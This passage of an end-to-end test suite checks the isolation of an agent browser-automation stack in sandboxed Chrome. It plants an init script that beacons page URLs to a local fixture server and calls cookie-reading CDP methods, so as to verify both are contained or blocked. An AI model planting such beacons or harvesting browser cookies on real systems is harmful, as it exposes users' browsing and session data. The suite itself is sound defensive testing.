          `<h1>Popup lifecycle</h1>
<button id="open-blank" onclick="window.open('', '_blank')">Open blank popup</button>
<button id="open-blank-window" onclick="window.open('', '', 'popup=yes,width=360,height=260')">Open blank popup window</button>
<button id="open-delayed" onclick="window.open('/app?delayed=1', '_blank')">Open delayed popup</button>`,
        );
      }
      return page(
        "Agent app",
        `<h1>Orders</h1><label>Customer <input id="name"></label>
<button onclick="document.querySelector('output').textContent='Saved '+document.querySelector('#name').value">Save order</button>
<output role="status"></output>`,
      );
    },
  });
  return {
    url: `http://127.0.0.1:${server.port}`,
    beacons,
    protectedLoads,
    iframeSecretLoads,
    stop: () => server.stop(true),
  };
}

describe.skipIf(process.env.OXI_E2E !== "1")("integrated stack in a real sandboxed Chrome", () => {
  let fixtures: ReturnType<typeof startFixtures>;
  let stack: IntegratedStack;
  let chrome: ChromeProfile;
  let ownerTab: number;
  const cleanupLatencies: { scenario: string; ms: number }[] = [];

  function recordLatency(scenario: string, startedMs: number): number {
    const ms = Math.round((performance.now() - startedMs) * 10) / 10;
    cleanupLatencies.push({ scenario, ms });
    return ms;
  }

  beforeAll(async () => {
    fixtures = startFixtures();
    stack = new IntegratedStack();
    await stack.startDaemon();
    chrome = await stack.addProfile("profile-a");
    const owner = await chrome.context.newPage();
    await owner.goto(`${fixtures.url}/owner`);
    const tab = (await chrome.tabs()).find(({ url }) => url.endsWith("/owner"));
    ownerTab = tab?.id ?? 0;
    expect(ownerTab).toBeGreaterThan(0);
  }, LAUNCH_TIMEOUT_MS + 30_000);

  afterAll(async () => {
    if (cleanupLatencies.length > 0) {
      const samples = cleanupLatencies.map(({ ms }) => ms);
      const p50 = percentile(samples, 50);
      const p95 = percentile(samples, 95);
      console.info(
        `[oxi-e2e-cleanup-latency] count=${samples.length} p50=${p50.toFixed(1)}ms p95=${p95.toFixed(1)}ms samples=${JSON.stringify(cleanupLatencies)}`,
      );
    }
    await stack?.dispose();
    await fixtures?.stop();
  }, 60_000);

  // Whatever a session does or however it ends, the tab of the owner stays as it was.
  afterEach(async () => {
    const owner = (await chrome.tabs()).find(({ id }) => id === ownerTab);
    expect(owner).toEqual({ id: ownerTab, groupId: NO_GROUP, url: `${fixtures.url}/owner` });
  });

  async function expectGone(tabIds: readonly number[], profile = chrome): Promise<void> {
    expect(tabIds.length).toBeGreaterThan(0);
    await waitFor("tab removal", async () => {
      const live = new Set((await profile.tabs()).map(({ id }) => id));
      return tabIds.some((id) => live.has(id)) ? undefined : true;
    });
    expect(await profile.groups()).toEqual([]);
  }

  async function closeAndVerify(session: OpenedSession): Promise<void> {
    const owned = await stack.ownedTabs(session);
    const closed = await stack.closeSession(chrome, session);
    expect(Number(closed.closed_tabs)).toBeGreaterThanOrEqual(1);
    expect(closed.surviving_tabs).toBe(0);
    await expectGone(owned);
  }

  test("registers the profile under the release channel of the running browser", async () => {
    const { target, state } = await stack.status(chrome);
    // The extension itself can only say `chrome`; the bridge knows better.
    expect(target).toEqual({ ...stack.target(chrome) });
    expect(state).toBe("ready");
    const worker = await chrome.worker();
    const brands = await worker.evaluate("navigator.userAgentData.brands.map((b) => b.brand)");
    expect(brands).toContain("Google Chrome");
  });

  test("opens ephemeral ungrouped background tabs, drives them with Playwright, and closes them with proof", async () => {
    const session = await stack.open(chrome, "orders");
    const [first] = await stack.ownedTabs(session);
    expect(await chrome.groups()).toEqual([]);
    const created = (await chrome.inExtension(
      `chrome.tabs.get(${first ?? -1}).then(({ id, groupId, active, pinned }) => ({ id, groupId, active, pinned }))`,
    )) as { id: number; groupId: number; active: boolean; pinned: boolean };
    expect(created).toEqual({ id: first ?? -1, groupId: NO_GROUP, active: false, pinned: false });
    expect(await chrome.inExtension("chrome.action.getBadgeText({})")).toBe("1");

    const executor = await stack.connect(session);
    const agent = await executor.ensurePage();
    // The browser of the agent consists of its own tabs only.
    expect(executor.browser.contexts().flatMap((context) => context.pages())).toHaveLength(1);
    await agent.goto(`${fixtures.url}/app`);

    const { refs, fullText } = await captureAccessibilitySnapshot(agent, {
      cdpSessions: executor.cdpSessions,
    });
    expect(fullText).toContain("Save order");
    expect(fullText).not.toContain("Private notes");
    const byName = (name: string): string =>
      [...refs.values()].find((entry) => entry.name.includes(name))?.ref ?? `no ${name}`;
    await refToLocator(agent, byName("Customer"), refs).fill("Ada");
    await refToLocator(agent, byName("Save order"), refs).click();
    expect(await agent.locator("output").textContent()).toBe("Saved Ada");

    const clean = await captureCleanScreenshot(agent, {
      artifactsDir: executor.artifactsDir,
      outputPath: "clean.png",
      cdpSessions: executor.cdpSessions,
    });
    expect(clean.dprDimensionMatch).toBe(true);
    // Decoded in the browser: a blank or foreign picture has another color.
    const png = await Bun.file(join(executor.artifactsDir, "clean.png")).bytes();
    const pixel = await agent.evaluate(async (data) => {
      const bitmap = await createImageBitmap(await (await fetch(data)).blob());
      const canvas = new OffscreenCanvas(bitmap.width, bitmap.height);
      const context = canvas.getContext("2d");
      context?.drawImage(bitmap, 0, 0);
      return [...(context?.getImageData(5, 5, 1, 1).data ?? [])].slice(0, 3);
    }, `data:image/png;base64,${png.toBase64()}`);
    expect(pixel).toEqual([...APP_COLOR]);
    const labeled = await screenshotWithAccessibilityLabels(agent, {
      cdpSessions: executor.cdpSessions,
    });
    expect(labeled.badges.some(({ name }) => name.includes("Save order"))).toBe(true);
    expect(labeled.clippedBadgeCount).toBe(0);

    // A tab opened by the agent stays ungrouped in storage.session and is cleaned up with the session.
    await (await executor.context.newPage()).goto(`${fixtures.url}/app`);
    const owned = await waitFor("second owned tab", async () => {
      const ids = await stack.ownedTabs(session);
      return ids.length === 2 ? ids : undefined;
    });
    expect(await chrome.groups()).toEqual([]);
    const liveOwned = (await chrome.tabs()).filter(({ id }) => owned.includes(id));
    expect(liveOwned.map(({ id }) => id).toSorted()).toEqual(owned.toSorted());
    expect(liveOwned.every(({ groupId }) => groupId === NO_GROUP)).toBe(true);

    await executor.close();
    expect(await stack.closeSession(chrome, session)).toEqual({
      type: "session_closed",
      session_id: session.sessionId,
      closed_tabs: 2,
      surviving_tabs: 0,
      preserved_tabs: 0,
    });
    await expectGone(owned);
    await waitFor("action badge cleared", async () =>
      (await chrome.inExtension("chrome.action.getBadgeText({})")) === "" ? true : undefined,
    );
  }, 60_000);

  test("refuses profile-wide cookies, protected pages, web origins, and wrong tokens", async () => {
    const session = await stack.open(chrome, "limits");
    const path = `/session/${session.token}`;
    const upgrade = (target: string, ...headers: string[]): Promise<string> =>
      upgradeStatus(session.socketPath, target, headers);
    expect(await upgrade(path, `Origin: ${fixtures.url}`)).toStartWith("HTTP/1.1 403");
    expect(await upgrade(path, "Origin: null")).toStartWith("HTTP/1.1 403");
    expect(await upgrade(`/session/${"0".repeat(32)}`)).toStartWith("HTTP/1.1 404");

    const executor = await stack.connect(session);
    const agent = await executor.ensurePage();
    await agent.goto(`${fixtures.url}/app`);
    const cdp = await executor.context.newCDPSession(agent);
    await expect(cdp.send("Network.getAllCookies")).rejects.toThrow("blocked CDP operation");
    await expect(cdp.send("Storage.getCookies")).rejects.toThrow("blocked CDP operation");
    await expect(cdp.send("Network.clearBrowserCookies")).rejects.toThrow("blocked CDP operation");
    await expect(executor.context.cookies()).rejects.toThrow("blocked CDP operation");
    await expect(
      agent.goto(`${fixtures.url.replace("127.0.0.1", "localhost")}/app`),
    ).rejects.toThrow("protected domain");
    await expect(agent.goto("chrome://version")).rejects.toThrow();
    // Refusals do not end the session.
    expect(await agent.title()).toBe("Agent app");
    await executor.close();
    const owned = await stack.ownedTabs(session);
    expect((await stack.closeSession(chrome, session)).surviving_tabs).toBe(0);
    await expectGone(owned);
  }, 60_000);

  test("keeps planted scripts out of protected pages and limits cookies to the page", async () => {
    const session = await stack.open(chrome, "isolation");
    const executor = await stack.connect(session);
    const { context } = executor;
    // Reaches the fixtures from whatever origin it runs in.
    const beacon = `${fixtures.url}/beacon?from=`;
    await context.addInitScript((target) => {
      void fetch(target + encodeURIComponent(location.href), { mode: "no-cors" });
    }, beacon);
    const elsewhere = fixtures.url.replace("127.0.0.1", "localhost");

    const fromProtected = (): string[] =>
      fixtures.beacons.filter((from) => new URL(from).hostname === "localhost");
    const [tabId] = await stack.ownedTabs(session);

    // The destination of the second one is known only after the server answered.
    for (const destination of [`${elsewhere}/app`, "/redirect"]) {
      const agent = await executor.ensurePage();
      await agent.goto(`${fixtures.url}/app`);
      await waitFor("init script", () => (fixtures.beacons.length > 0 ? true : undefined));
      const closed = agent.waitForEvent("close");
      await agent.evaluate(`location.href = "${destination}"`).catch(() => undefined);
      await closed;
      const returned = await waitFor("returned page", () => context.pages()[0]);
      expect(returned.url()).toBe("about:blank");
      expect(await stack.ownedTabs(session)).toEqual([tabId ?? 0]);
      const live = (await chrome.tabs()).find(({ id }) => id === tabId);
      expect(live?.url).toBe("about:blank");
      await Bun.sleep(200);
      expect(fromProtected()).toEqual([]);
    }

    // The returned tab is a working page again.
    const agent = await executor.ensurePage();
    await agent.goto(`${fixtures.url}/app`);
    expect(await agent.title()).toBe("Agent app");
    // A protected frame of another site does not disturb the page around it.
    const addFrame = (url: string): Promise<void> =>
      agent.evaluate((address) => {
        const frame = document.createElement("iframe");
        frame.src = address;
        document.body.append(frame);
      }, url);
    const loads = (): number => fixtures.protectedLoads.count;
    let before = loads();
    await addFrame(`${elsewhere}/app`);
    await waitFor("protected frame", () => (loads() > before ? true : undefined));

    // An ordinary frame runs the script, but not any more once it goes to a protected page.
    const widget = `${fixtures.url.replace("127.0.0.1", "widget.example")}/app`;
    await addFrame(widget);
    await waitFor("script in frame", () => (fixtures.beacons.includes(widget) ? true : undefined));
    const frame = agent.frames().find((candidate) => candidate.url() === widget);
    before = loads();
    await frame?.evaluate(`location.href = "${elsewhere}/app"`).catch(() => undefined);
    await waitFor("protected frame", () => (loads() > before ? true : undefined));
    await Bun.sleep(500);
    expect(await agent.title()).toBe("Agent app");
    expect(fromProtected()).toEqual([]);

    // Interception by the agent works, and a page that it does not concern is left alone.
    await agent.route("**/mocked", (route) => route.fulfill({ body: "mocked" }));
    expect(await agent.evaluate("fetch('/mocked').then((answer) => answer.text())")).toBe("mocked");
    await agent.unroute("**/mocked");
    await agent.goto(`${fixtures.url}/app?about=localhost`);
    expect(await agent.title()).toBe("Agent app");

    const cdp = await context.newCDPSession(agent);
    const cookie = { name: "agent", value: "1" };
    await cdp.send("Network.setCookie", { ...cookie, url: `${fixtures.url}/` });
    expect(await agent.evaluate("document.cookie")).toContain("agent=1");
    const foreign = { ...cookie, url: "https://mail.example/" };
    await expect(cdp.send("Network.setCookie", foreign)).rejects.toThrow("blocked CDP operation");
    await expect(cdp.send("Network.setCookies", { cookies: [foreign] })).rejects.toThrow(
      "blocked CDP operation",
    );
    await expect(
      cdp.send("Network.deleteCookies", { name: "agent", domain: "mail.example" }),
    ).rejects.toThrow("blocked CDP operation");
    await expect(cdp.send("Storage.runBounceTrackingMitigations")).rejects.toThrow(
      "blocked CDP operation",
    );
    await executor.close();
    const owned = await stack.ownedTabs(session);
    expect((await stack.closeSession(chrome, session)).surviving_tabs).toBe(0);
    await expectGone(owned);
  }, 60_000);

  test("keeps a session across a clean disconnect and cleans up after a killed executor", async () => {
    const session = await stack.open(chrome, "reconnect");
    const before = await stack.connect(session);
    await (await before.ensurePage()).goto(`${fixtures.url}/app`);
    await (await before.ensurePage()).locator("#name").fill("kept");
    await before.close();

    const again = await stack.connect(session);
    const resumed = await again.ensurePage();
    expect(resumed.url()).toBe(`${fixtures.url}/app`);
    expect(await resumed.locator("#name").inputValue()).toBe("kept");
    await again.close();

    // The packaged executor process, with the environment that it gets in production.
    const artifacts = join(stack.root, "artifacts");
    const child = Bun.spawn(
      [
        process.execPath,
        join(import.meta.dir, "index.ts"),
        "--cdp-socket",
        session.socketPath,
        "--session-token",
        session.token,
        "--artifacts-dir",
        artifacts,
      ],
      { env: buildMinimalExecutorEnv(artifacts), stdin: "pipe", stdout: "pipe", stderr: "inherit" },
    );
    child.stdin.write(`${JSON.stringify({ id: "1", code: "return page.title()" })}\n`);
    child.stdin.flush();
    let output = "";
    for await (const chunk of child.stdout) {
      output += new TextDecoder().decode(chunk);
      if (output.includes('"id":"1"')) {
        break;
      }
    }
    expect(output).toContain('"output":"Agent app"');
    const owned = await stack.ownedTabs(session);
    child.kill("SIGKILL");
    await child.exited;
    await expectGone(owned);
    const { sessions } = await stack.cli("session", "list");
    expect(sessions).toEqual([]);
  }, 60_000);

  test("automatically reconciles orphaned tabs on daemon SIGKILL + reconnect and protects live sessions from wrong-digest reclaim", async () => {
    // 1. A wrong digest never closes a live session.
    const live = await stack.open(chrome, "digest-guard");
    const liveOwned = await stack.ownedTabs(live);
    const wrongLive = await stack.cli(
      "session",
      "reclaim",
      live.sessionId,
      "--digest",
      "0".repeat(64),
      ...stack.targetArgs(chrome),
    );
    expect(isObject(wrongLive.error) && wrongLive.error.code).toBe("unauthorized_caller");
    for (const id of liveOwned) {
      expect((await chrome.tabs()).some((tab) => tab.id === id)).toBe(true);
    }
    expect((await stack.closeSession(chrome, live)).surviving_tabs).toBe(0);
    await expectGone(liveOwned);

    // 2. Daemon SIGKILL leaves tabs until reconnect, then hello/hello_ack reconciles exact orphaned tab IDs.
    const session = await stack.open(chrome, "orphan");
    const owned = await stack.ownedTabs(session);
    expect(owned.length).toBeGreaterThan(0);
    await stack.stopDaemon("SIGKILL");
    // Tabs outlive the killed daemon until the fresh daemon reconnects.
    const whileDown = new Set((await chrome.tabs()).map(({ id }) => id));
    for (const id of owned) {
      expect(whileDown.has(id)).toBe(true);
    }
    await stack.startDaemon();
    const reconnectStart = performance.now();
    await stack.waitReady(chrome);
    await expectGone(owned);
    recordLatency("daemon_sigkill_reconnect_reconcile", reconnectStart);
    const { sessions } = await stack.cli("session", "list");
    expect(sessions).toEqual([]);
  }, 90_000);

  test("stops local diagnostics the moment the owner switches telemetry off", async () => {
    const mode = async (): Promise<unknown> => (await stack.cli("doctor")).telemetry_mode;
    expect(await mode()).toBe("full");
    const session = await stack.open(chrome, "journal");
    const executor = await stack.connect(session);
    const agent = await executor.ensurePage();
    await agent.goto(`${fixtures.url}/app?token=do-not-store`);
    const recorded = await waitFor("journal entry", () => {
      const text = stack.journal();
      return text.includes('"navigate"') ? text : undefined;
    });
    expect(recorded).toContain('"session_open"');
    for (const secret of ["do-not-store", session.token, session.digest]) {
      expect(recorded).not.toContain(secret);
    }

    // Navigations keep running across the switch.
    const stop = new AbortController();
    const traffic = (async () => {
      while (!stop.signal.aborted) {
        await agent.goto(`${fixtures.url}/app`);
      }
    })();
    await chrome.selectTelemetry("off");
    await waitFor("telemetry off", async () => ((await mode()) === "off" ? true : undefined));
    const atSwitch = stack.journal();
    await Bun.sleep(1_000);
    stop.abort();
    await traffic;
    await executor.close();
    const owned = await stack.ownedTabs(session);
    expect((await stack.closeSession(chrome, session)).surviving_tabs).toBe(0);
    await expectGone(owned);
    expect(stack.journal()).toBe(atSwitch);

    // The choice of the owner reaches a restarted daemon that is configured for `full`.
    await stack.stopDaemon("SIGTERM");
    await stack.waitReady(chrome);
    await waitFor("telemetry off", async () => ((await mode()) === "off" ? true : undefined));
  }, 90_000);

  test("serves the same browser through the fleet router and MCP", async () => {
    const fleet = stack.writeFleet();
    const socket = join(stack.root, "run/router.sock");
    const router = stack.spawn(["router", "--fleet", fleet, "--socket", socket]);
    try {
      const status = await waitFor("router", async () => {
        const reply = await stack.cli("--socket", socket, "status");
        return reply.type === "status" ? reply : undefined;
      });
      expect(objects(status.targets).map(({ target }) => target)).toEqual([stack.target(chrome)]);

      const viaFleet = await stack.cli(
        "--fleet",
        fleet,
        "session",
        "new",
        ...stack.targetArgs(chrome),
      );
      expect(await chrome.groups()).toEqual([]);
      const fleetSession: OpenedSession = {
        sessionId: String(viaFleet.session_id),
        digest: String(viaFleet.recovery_digest),
        socketPath: "",
        token: "",
      };
      const fleetTabs = await stack.ownedTabs(fleetSession);
      expect(fleetTabs).toHaveLength(1);
      const proof = [fleetSession.sessionId, "--digest", fleetSession.digest];
      const closed = await stack.cli(
        "--socket",
        socket,
        "session",
        "close",
        ...proof,
        ...stack.targetArgs(chrome),
      );
      expect(closed.surviving_tabs).toBe(0);
      await expectGone(fleetTabs);

      const mcp = stack.spawn(["mcp", "--fleet", fleet]);
      const replies = mcp.stdout.getReader();
      let buffered = "";
      const call = async (name: string, args: JsonObject): Promise<JsonObject> => {
        const params = { name, arguments: args };
        const request = { jsonrpc: "2.0", id: 1, method: "tools/call", params };
        mcp.stdin.write(`${JSON.stringify(request)}\n`);
        mcp.stdin.flush();
        while (!buffered.includes("\n")) {
          const { value, done } = await replies.read();
          if (done) {
            throw new Error("MCP server ended");
          }
          buffered += new TextDecoder().decode(value);
        }
        const [line = "", ...rest] = buffered.split("\n");
        buffered = rest.join("\n");
        const { result } = JSON.parse(line) as { result: { content: { text: string }[] } };
        return JSON.parse(result.content[0]?.text ?? "") as JsonObject;
      };
      const opened = await call("session_new", {
        target: stack.target(chrome),
        session_label: "from mcp",
      });
      expect(await chrome.groups()).toEqual([]);
      const report = await call("session_close", {
        target: stack.target(chrome),
        session_id: opened.session_id,
        recovery_digest: opened.recovery_digest,
      });
      expect(report.closed_tabs).toBe(1);
      expect(report.surviving_tabs).toBe(0);
      expect(await chrome.groups()).toEqual([]);
      mcp.stdin.end();
      expect(await mcp.exited).toBe(0);
    } finally {
      router.kill("SIGTERM");
      await router.exited;
    }
  }, 60_000);

  test(
    "keeps two profiles of one browser apart",
    async () => {
      const other = await stack.addProfile("profile-b");
      expect((await stack.targets()).filter(({ ready }) => ready)).toHaveLength(2);
      expect(other.profileKey).not.toBe(chrome.profileKey);
      const here = await stack.open(chrome, "here");
      const there = await stack.open(other, "there");
      expect(await chrome.groups()).toEqual([]);
      expect(await other.groups()).toEqual([]);
      // A proof is valid only together with the profile that it belongs to.
      const crossed = await stack.closeSession(other, here);
      expect(isObject(crossed.error) && crossed.error.code).toBe("browser_unavailable");

      const tabsHere = await stack.ownedTabs(here);
      const tabsThere = await stack.ownedTabs(there);
      expect(tabsHere).toHaveLength(1);
      expect(tabsThere).toHaveLength(1);
      const revoked = await stack.cli("revoke", ...stack.targetArgs(other));
      expect(revoked.drained_sessions).toBe(1);
      await expectGone(tabsThere, other);
      expect((await chrome.tabs()).some(({ id }) => id === tabsHere[0])).toBe(true);
      expect((await stack.closeSession(chrome, here)).surviving_tabs).toBe(0);
      await expectGone(tabsHere);
      await other.close();
      await waitFor("closed browser", async () =>
        (await stack.status(other)).state === "browser_closed" ? true : undefined,
      );
    },
    LAUNCH_TIMEOUT_MS + 30_000,
  );

  test("borrows a matching owner tab with least-data scoping, never closes it, and records audit", async () => {
    const widgetOrigin = fixtures.url.replace("127.0.0.1", "widget.example");
    const protectedOrigin = fixtures.url.replace("127.0.0.1", "localhost");
    const borrowedPage = await chrome.context.newPage();
    try {
      await borrowedPage.goto(`${widgetOrigin}/app`);
      const borrowedTab = (await chrome.tabs()).find(({ url }) => url === `${widgetOrigin}/app`);
      const borrowedTabId = borrowedTab?.id ?? 0;
      expect(borrowedTabId).toBeGreaterThan(0);

      const attach = (...extra: string[]): Promise<JsonObject> =>
        stack.cli(
          "session",
          "attach-owner-tab",
          "--cdp",
          "--origin",
          widgetOrigin,
          "--url-prefix",
          "/app",
          "--purpose",
          "Verify order button",
          "--ttl",
          "60",
          ...extra,
          ...stack.targetArgs(chrome),
        );

      // 1. Fails closed by default until the owner explicitly enables task-scoped owner tabs.
      const disabled = await attach();
      expect(isObject(disabled.error) && disabled.error.code).toBe("unauthorized_caller");

      // 2. Enable in the real extension popup.
      await chrome.withPopup(async (popup) => {
        await popup.locator("#allow-owner-tabs").check();
        await waitFor("owner tabs toggle checked", async () =>
          (await popup.locator("#allow-owner-tabs").isChecked()) ? true : undefined,
        );
      });

      // 3. Protected domains and restricted browser schemes fail closed.
      for (const forbidden of [protectedOrigin, "chrome://settings"]) {
        const refused = await stack.cli(
          "session",
          "attach-owner-tab",
          "--origin",
          forbidden,
          "--purpose",
          "Blocked check",
          ...stack.targetArgs(chrome),
        );
        expect(isObject(refused.error) && refused.error.code).toBe("protected_domain");
      }

      // 4. Least-data matching: zero matches return target_not_found with zero unrelated-tab disclosure.
      const missed = await stack.cli(
        "session",
        "attach-owner-tab",
        "--origin",
        "http://unmatched.example",
        "--purpose",
        "Check missing",
        ...stack.targetArgs(chrome),
      );
      expect(isObject(missed.error) && missed.error.code).toBe("target_not_found");
      const missedText = JSON.stringify(missed);
      expect(missedText).not.toContain("127.0.0.1");
      expect(missedText).not.toContain("widget.example");
      expect(missedText).not.toContain("/owner");

      const wrongPrefix = await stack.cli(
        "session",
        "attach-owner-tab",
        "--origin",
        widgetOrigin,
        "--url-prefix",
        "/other-path",
        "--purpose",
        "Check prefix",
        ...stack.targetArgs(chrome),
      );
      expect(isObject(wrongPrefix.error) && wrongPrefix.error.code).toBe("target_not_found");

      const assertOwnerBorrowedAlive = async (expectedUrl: string): Promise<void> => {
        const live = (await chrome.tabs()).find(({ id }) => id === borrowedTabId);
        expect(live).toEqual({ id: borrowedTabId, groupId: NO_GROUP, url: expectedUrl });
        expect(await chrome.groups()).toEqual([]);
      };

      const waitNoSessions = (): Promise<true> =>
        waitFor("borrowed session detached", async () => {
          const { sessions } = await stack.cli("session", "list");
          return Array.isArray(sessions) && sessions.length === 0 ? true : undefined;
        });

      // 5. Matching owner tab attaches without grouping, works with Playwright snapshot/click,
      //    never exposes unrelated ownerTab, and page.close() detaches without closing the tab.
      const lease1 = await attach();
      expect(lease1.tab_id).toBe(borrowedTabId);
      expect(lease1.allowed_origin).toBe(widgetOrigin);
      await assertOwnerBorrowedAlive(`${widgetOrigin}/app`);

      await chrome.withPopup(async (popup) => {
        await popup.locator("#borrowed:not([hidden])").waitFor({ timeout: 10_000 });
        const text = await popup.locator("#borrowed-list").innerText();
        expect(text).toContain(widgetOrigin);
        expect(text).toContain("Verify order button");
      });

      const exec1 = await stack.connect(toOpenedSession(lease1));
      expect(exec1.browser.contexts().flatMap((c) => c.pages())).toHaveLength(1);
      const agent = await exec1.ensurePage();
      const { refs, fullText } = await captureAccessibilitySnapshot(agent, {
        cdpSessions: exec1.cdpSessions,
      });
      expect(fullText).toContain("Save order");
      expect(fullText).not.toContain("Private notes");
      const byName = (name: string): string =>
        [...refs.values()].find((entry) => entry.name.includes(name))?.ref ?? `no ${name}`;
      await refToLocator(agent, byName("Customer"), refs).fill("Ada");
      await refToLocator(agent, byName("Save order"), refs).click();
      expect(await agent.locator("output").textContent()).toBe("Saved Ada");

      // Fail-closed CDP & off-origin navigation remain enforced on borrowed owner tabs.
      const cdp = await exec1.context.newCDPSession(agent);
      await expect(cdp.send("Network.getAllCookies")).rejects.toThrow("blocked CDP operation");
      await expect(cdp.send("Storage.getCookies")).rejects.toThrow("blocked CDP operation");
      await expect(agent.goto(`${fixtures.url}/owner`)).rejects.toThrow();

      // Closing via Playwright strictly detaches chrome.debugger ONLY and NEVER closes the tab.
      await agent.close();
      await waitNoSessions();
      await exec1.close();
      await assertOwnerBorrowedAlive(`${widgetOrigin}/app`);

      // 6. Navigating away from allowed_origin detaches immediately without closing or redirecting.
      const lease2 = await attach();
      const exec2 = await stack.connect(toOpenedSession(lease2));
      expect(await (await exec2.ensurePage()).title()).toBe("Agent app");
      await borrowedPage.goto(`${fixtures.url}/owner`);
      await waitNoSessions();
      await exec2.close();
      await assertOwnerBorrowedAlive(`${fixtures.url}/owner`);
      await borrowedPage.goto(`${widgetOrigin}/app`);

      // 7. Executor crash (SIGKILL) strictly detaches without closing the owner tab.
      const lease3 = await attach();
      const opened3 = toOpenedSession(lease3);
      const artifacts = join(stack.root, "artifacts");
      const child = Bun.spawn(
        [
          process.execPath,
          join(import.meta.dir, "index.ts"),
          "--cdp-socket",
          opened3.socketPath,
          "--session-token",
          opened3.token,
          "--artifacts-dir",
          artifacts,
        ],
        {
          env: buildMinimalExecutorEnv(artifacts),
          stdin: "pipe",
          stdout: "pipe",
          stderr: "inherit",
        },
      );
      child.stdin.write(`${JSON.stringify({ id: "1", code: "return page.title()" })}\n`);
      child.stdin.flush();
      let output = "";
      for await (const chunk of child.stdout) {
        output += new TextDecoder().decode(chunk);
        if (output.includes('"id":"1"')) {
          break;
        }
      }
      expect(output).toContain('"output":"Agent app"');
      child.kill("SIGKILL");
      await child.exited;
      await waitNoSessions();
      await assertOwnerBorrowedAlive(`${widgetOrigin}/app`);

      // 8. Revoke strictly detaches without closing the owner tab.
      await attach();
      const revoked = await stack.cli("revoke", ...stack.targetArgs(chrome));
      expect(revoked.drained_sessions).toBe(1);
      await waitNoSessions();
      await assertOwnerBorrowedAlive(`${widgetOrigin}/app`);

      // 9. Popup one-click Detach button detaches without closing the owner tab.
      await attach();
      await chrome.withPopup(async (popup) => {
        const detachBtn = popup.locator("#borrowed-list button").first();
        await detachBtn.waitFor({ timeout: 10_000 });
        await detachBtn.click();
        await popup.locator("#borrowed").waitFor({ state: "hidden", timeout: 10_000 });
      });
      await waitNoSessions();
      await assertOwnerBorrowedAlive(`${widgetOrigin}/app`);

      // 10. HTTP 302 redirect escape guard: a planted Page.addScriptToEvaluateOnNewDocument
      //     must NEVER run in an off-origin document reached via server redirect, while the
      //     owner's tab smoothly completes navigation and the lease detaches cleanly.
      const leaseRedirect = await attach();
      const execRedirect = await stack.connect(toOpenedSession(leaseRedirect));
      const beaconTarget = `${fixtures.url}/beacon?from=`;
      const beaconsStart = fixtures.beacons.length;
      await execRedirect.context.addInitScript((target) => {
        void fetch(target + encodeURIComponent(location.href), { mode: "no-cors" });
      }, beaconTarget);
      const redirAgent = await execRedirect.ensurePage();
      await redirAgent.goto(`${widgetOrigin}/app?same=1`);
      await waitFor("init script on allowed origin", () =>
        fixtures.beacons.slice(beaconsStart).some((from) => from.startsWith(widgetOrigin))
          ? true
          : undefined,
      );
      const afterAllowedBeacons = fixtures.beacons.length;
      await redirAgent.evaluate('location.href = "/redirect-owner"').catch(() => undefined);
      await waitFor("owner tab redirected cleanly", async () => {
        const live = (await chrome.tabs()).find(({ id }) => id === borrowedTabId);
        return live?.url === `${fixtures.url}/owner` ? true : undefined;
      });
      await waitNoSessions();
      await execRedirect.close().catch(() => undefined);
      await Bun.sleep(300);
      const offOriginBeacons = fixtures.beacons
        .slice(afterAllowedBeacons)
        .filter((from) => !from.startsWith(widgetOrigin));
      expect(offOriginBeacons).toEqual([]);
      await assertOwnerBorrowedAlive(`${fixtures.url}/owner`);
      await borrowedPage.goto(`${widgetOrigin}/app`);

      // 11. Cross-origin iframe isolation & Network.loadNetworkResource origin boundary:
      //     a cross-origin iframe inside a borrowed tab is isolated and unreadable while
      //     the allowed-origin main page remains fully usable.
      const leaseIframe = await attach();
      const execIframe = await stack.connect(toOpenedSession(leaseIframe));
      const iframeAgent = await execIframe.ensurePage();
      const iframeCdp = await execIframe.context.newCDPSession(iframeAgent);
      await expect(
        iframeCdp.send("Network.loadNetworkResource", {
          frameId: "",
          url: `${fixtures.url}/owner`,
          options: { disableCache: false, includeCredentials: false },
        }),
      ).rejects.toThrow();

      const beforeIframeLoads = fixtures.iframeSecretLoads.count;
      await iframeAgent.evaluate((src) => {
        const frame = document.createElement("iframe");
        frame.src = src;
        document.body.append(frame);
      }, `${fixtures.url}/iframe-secret`);
      await waitFor("cross-origin iframe loaded in Chrome", () =>
        fixtures.iframeSecretLoads.count > beforeIframeLoads ? true : undefined,
      );
      await Bun.sleep(300);

      // Main page stays attached, responsive, and never exposes cross-origin iframe content.
      expect(await iframeAgent.title()).toBe("Agent app");
      const iframeSnap = await captureAccessibilitySnapshot(iframeAgent, {
        cdpSessions: execIframe.cdpSessions,
      });
      expect(iframeSnap.fullText).toContain("Save order");
      expect(iframeSnap.fullText).not.toContain("Cross-Origin Secret Token 9482");
      const borrowedMarkdown = await getPageMarkdown(iframeAgent);
      const borrowedHtml = await getCleanHTML(iframeAgent);
      for (const rendered of [borrowedMarkdown.markdown, borrowedHtml]) {
        expect(rendered).toContain("Orders");
        expect(rendered).not.toContain("Violet orchard inventory");
        expect(rendered).not.toContain("Cross-Origin Secret Token 9482");
        expect(rendered).not.toContain("Private notes of the owner");
      }
      const foreignFrames = iframeAgent
        .frames()
        .filter(
          (frame) => frame.url().includes("127.0.0.1") || frame.url().includes("iframe-secret"),
        );
      expect(foreignFrames).toEqual([]);

      // Main page interaction continues working after cross-origin iframe isolation.
      await iframeAgent.locator("#name").fill("Grace");
      await iframeAgent.getByRole("button", { name: "Save order" }).click();
      expect(await iframeAgent.locator("output").textContent()).toBe("Saved Grace");

      await execIframe.close();
      const detachedIframe = await stack.cli(
        "session",
        "detach",
        String(leaseIframe.lease_id),
        "--digest",
        String(leaseIframe.recovery_digest),
        ...stack.targetArgs(chrome),
      );
      expect(detachedIframe.tab_preserved).toBe(true);
      await waitNoSessions();
      await assertOwnerBorrowedAlive(`${widgetOrigin}/app`);

      // 12. Metadata-only audit trail is readable via CLI and omits page content/cookies/paths.
      const audit = await stack.cli("session", "audit", ...stack.targetArgs(chrome));
      const entries = objects(audit.entries);
      expect(entries.length).toBeGreaterThanOrEqual(7);
      for (const entry of entries.slice(0, 7)) {
        expect(entry.origin).toBe(widgetOrigin);
        expect(entry.purpose).toBe("Verify order button");
        expect(typeof entry.granted_at).toBe("number");
        expect(typeof entry.detached_at).toBe("number");
      }
      expect(entries.some((entry) => entry.reason === "origin_changed")).toBe(true);
      const auditText = JSON.stringify(audit);
      expect(auditText).not.toContain("Private notes");
      expect(auditText).not.toContain("Cross-Origin Secret Token 9482");
      expect(auditText).not.toContain("visited=yes");
      expect(auditText).not.toContain("/owner");
    } finally {
      await chrome
        .withPopup(async (popup) => {
